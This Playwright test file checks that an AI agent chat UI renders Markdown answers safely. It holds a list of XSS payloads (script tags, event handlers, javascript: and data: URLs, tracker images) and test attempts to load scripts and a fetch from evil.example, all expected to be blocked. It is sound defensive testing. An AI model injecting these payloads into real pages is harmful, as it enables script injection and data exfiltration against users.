import { type Page } from '@playwright/test';
import { answerEvent, mockChatSocket } from './support/chat-socket';
import { createAgent, seedChat, selectLatest } from './support/chat-data';
import { expect, test } from './support/signed-in';

// What an agent could print after it read a hostile web page or file (spec §10.4). Every line is
// an attack of its own; `window.__xss` records the ones that run.
const HOSTILE_ANSWER = [
  '# Ergebnis **fett**',
  '',
  '<script>window.__xss = "script"</script>',
  '',
  '<img src="https://tracker.example/pixel.gif" onerror="window.__xss = \'onerror\'">',
  '',
  '<svg onload="window.__xss = \'svg\'"><script>window.__xss = "svg-script"</script></svg>',
  '',
  '<iframe src="javascript:window.__xss = \'iframe\'"></iframe>',
  '',
  '<a href="javascript:window.__xss = \'raw-a\'" onclick="window.__xss = \'onclick\'">roh</a>',
  '',
  '[Klick](javascript:window.__xss=%27md-link%27) und [Mail](mailto:me@example.org)',
  '',
  '[Sicher](https://example.org/seite "Titel")',
  '',
  '![Bild](https://tracker.example/image.png)',
  '',
  '[Daten](data:text/html;base64,PHNjcmlwdD53aW5kb3cuX194c3MgPSAnZGF0YSc8L3NjcmlwdD4=)',
  '',
  '```html',
  '<script>window.__xss = "code"</script>',
  '```',
].join('\n');

/** Opens the chat of a new agent; with `socket` the page talks to the fake socket of the test. */
async function openChat(page: Page, withSocket = false) {
  await page.goto('/');
  await expect(page.getByRole('heading', { level: 2, name: 'Agents' })).toBeVisible();
  const agent = await createAgent(page, 'Markdown');
  // The page opens its socket on load, so the fake has to be in place before the chat opens.
  const socket = withSocket ? await mockChatSocket(page) : undefined;
  if (withSocket) {
    await page.route('**/api/chat/' + agent.id, async (route) => {
      const response = await route.fetch();
      const state = (await response.json()) as Record<string, unknown>;
      await route.fulfill({
        response,
        json: {
          ...state,
          chatSessionId: 1,
          runningSessionId: 1,
          runningRequestId: agent.id + '-markdown',
        },
      });
    });
  }
  await page.goto(`/agents/${agent.id}`);
  await expect(page.getByTestId('chat-title')).toHaveText(agent.name);
  await socket?.connected();
  if (withSocket) await expect(page.getByTestId('stop')).toBeVisible();
  return { agent, socket };
}

/** Everything the page must never do because of an answer: run code, ask a dialog, call out. */
function watchForTrouble(page: Page) {
  const trouble = { dialogs: [] as string[], requests: [] as string[] };
  page.on('dialog', (dialog) => {
    trouble.dialogs.push(dialog.message());
    void dialog.dismiss();
  });
  page.on('request', (request) => {
    if (request.url().includes('tracker.example')) trouble.requests.push(request.url());
  });
  return trouble;
}

const executed = (page: Page) =>
  page.evaluate(() => (window as unknown as { __xss?: string }).__xss ?? null);

test.describe('live answers', () => {
  // These two cases intercept the active session before the socket delivers its answer.
  test.use({ serviceWorkers: 'block' });
  test('§10.4: an answer is shown as Markdown', async ({ page }) => {
    const { agent, socket } = await openChat(page, true);

    socket?.emit(
      'chat.message',
      answerEvent(
        agent.id,
        '## Plan\n\n- eins\n- **zwei**\n\n| a | b |\n| - | - |\n| 1 | 2 |\n\n`code`\n\n~~~ts\nconst x = "<img src=x>";\n~~~',
      ),
    );

    const answer = page.getByTestId('message-text');
    await expect(answer.locator('h2')).toHaveText('Plan');
    await expect(answer.locator('li')).toHaveText(['eins', 'zwei']);
    await expect(answer.locator('li strong')).toHaveText('zwei');
    await expect(answer.locator('td')).toHaveText(['1', '2']);
    await expect(answer.locator('p code')).toHaveText('code');
    await expect(answer.locator('pre code .hljs-keyword')).toHaveText('const');
    await expect(answer.locator('pre code')).toHaveText('const x = "<img src=x>";');
    await expect(answer.locator('img')).toHaveCount(0);
  });

  test('§10.4: a hostile answer shows as inert text and nothing runs', async ({ page }) => {
    const trouble = watchForTrouble(page);
    const { agent, socket } = await openChat(page, true);

    socket?.emit('chat.message', answerEvent(agent.id, HOSTILE_ANSWER));

    const answer = page.getByTestId('message-text');
    await expect(answer.locator('h1 strong')).toHaveText('fett');
    // The raw HTML of the agent shows as the text it wrote.
    await expect(answer).toContainText('<script>window.__xss = "script"</script>');
    await expect(answer).toContainText('<iframe src="javascript:');

    const body = answer.getByTestId('markdown-body');
    await expect(
      body.locator('script, img, svg, iframe, form, input, style, link, object, embed'),
    ).toHaveCount(0);
    const handlers = await body.evaluate((root) =>
      Array.from(root.querySelectorAll('*')).flatMap((element) =>
        element.getAttributeNames().filter((name) => name.startsWith('on') || name === 'style'),
      ),
    );
    expect(handlers).toEqual([]);

    // Only http, https and mailto links survive, each in a new tab without a handle on the page.
    const links = await body.locator('a').evaluateAll((anchors) =>
      anchors.map((anchor) => ({
        text: anchor.textContent,
        href: anchor.getAttribute('href'),
        target: anchor.getAttribute('target'),
        rel: anchor.getAttribute('rel'),
      })),
    );
    const behaviour = { target: '_blank', rel: 'noopener noreferrer' };
    expect(links).toEqual([
      { text: 'Mail', href: 'mailto:me@example.org', ...behaviour },
      { text: 'Sicher', href: 'https://example.org/seite', ...behaviour },
      // A remote image is no image: it is a link the user may follow.
      { text: 'Bild', href: 'https://tracker.example/image.png', ...behaviour },
    ]);
    await expect(body.getByText('Klick')).toBeVisible();
    await body.getByText('Klick').click();
    await body.getByText('Daten').click();

    expect(await executed(page)).toBeNull();
    expect(trouble.dialogs).toEqual([]);
    expect(trouble.requests).toEqual([]);
  });
});

test('§10.4: a hostile answer from the history is just as inert', async ({ page }) => {
  const trouble = watchForTrouble(page);
  await page.goto('/');
  const agent = await createAgent(page, 'Markdown history');
  seedChat(agent.id, [
    {
      startedAt: '2026-02-10T09:00:00.000Z',
      closed: false,
      messages: [
        { role: 'user', text: 'Lies die Seite', createdAt: '2026-02-10T09:00:00.000Z' },
        { role: 'agent', text: HOSTILE_ANSWER, createdAt: '2026-02-10T09:01:00.000Z' },
      ],
    },
  ]);

  await page.goto(`/agents/${agent.id}`);
  await selectLatest(page);
  await expect(page.getByTestId('message-text').last().locator('h1 strong')).toHaveText('fett');

  expect(await executed(page)).toBeNull();
  expect(trouble.dialogs).toEqual([]);
  expect(trouble.requests).toEqual([]);
});

test('§10.4: a long answer is rendered completely, piece by piece', async ({ page }) => {
  await page.goto('/');
  const agent = await createAgent(page, 'Markdown long');
  // About 55 KB, far over the 8,000 characters a message event carries, so the page loads it from the history.
  const paragraphs = Array.from(
    { length: 2_000 },
    (_, index) => `Absatz ${index + 1} mit **Text**.`,
  );
  seedChat(agent.id, [
    {
      startedAt: '2026-02-10T09:00:00.000Z',
      closed: false,
      messages: [
        { role: 'user', text: 'Schreib viel', createdAt: '2026-02-10T09:00:00.000Z' },
        { role: 'agent', text: paragraphs.join('\n\n'), createdAt: '2026-02-10T09:01:00.000Z' },
      ],
    },
  ]);

  await page.goto(`/agents/${agent.id}`);
  await selectLatest(page);

  const body = page.getByTestId('message-text').last().getByTestId('markdown-body');
  await expect(body.locator('p')).toHaveCount(paragraphs.length);
  await expect(body.locator('p').last()).toHaveText('Absatz 2000 mit Text.');
  await expect(page.getByTestId('markdown-plain')).toHaveCount(0);
});

test('§10.4: the browser enforces Trusted Types and the Content Security Policy', async ({
  page,
  violations,
}) => {
  await openChat(page);

  const attempts = await page.evaluate(async () => {
    const attempt = async (run: () => unknown) => {
      try {
        await run();
        return 'allowed';
      } catch (error) {
        return (error as Error).name;
      }
    };
    return {
      innerHtml: await attempt(() => {
        document.body.innerHTML = '<img src="x" onerror="window.__xss = 1">';
      }),
      insertAdjacent: await attempt(() => {
        document.body.insertAdjacentHTML('beforeend', '<b>x</b>');
      }),
      inlineScript: await attempt(() => {
        const script = document.createElement('script');
        script.textContent = 'window.__xss = 1';
        document.body.append(script);
      }),
      localScript: await attempt(() => {
        const script = document.createElement('script');
        script.src = '/theme-init.js';
      }),
      foreignScript: await attempt(() => {
        const script = document.createElement('script');
        script.src = 'https://evil.example/x.js';
      }),
      foreignWorker: await attempt(() => new Worker('https://evil.example/w.js')),
      stringHandler: await attempt(() => setTimeout('window.__xss = 1', 0)),
      foreignFetch: await attempt(() => fetch('https://evil.example/collect')),
    };
  });

  expect(attempts).toEqual({
    innerHtml: 'TypeError',
    insertAdjacent: 'TypeError',
    inlineScript: 'TypeError',
    localScript: 'TypeError',
    foreignScript: 'TypeError',
    foreignWorker: 'TypeError',
    stringHandler: 'TypeError',
    foreignFetch: 'TypeError',
  });
  expect(await executed(page)).toBeNull();
  // These attempts are the test; the refusals they cause are expected.
  expect(violations.length).toBeGreaterThan(0);
  violations.length = 0;
});
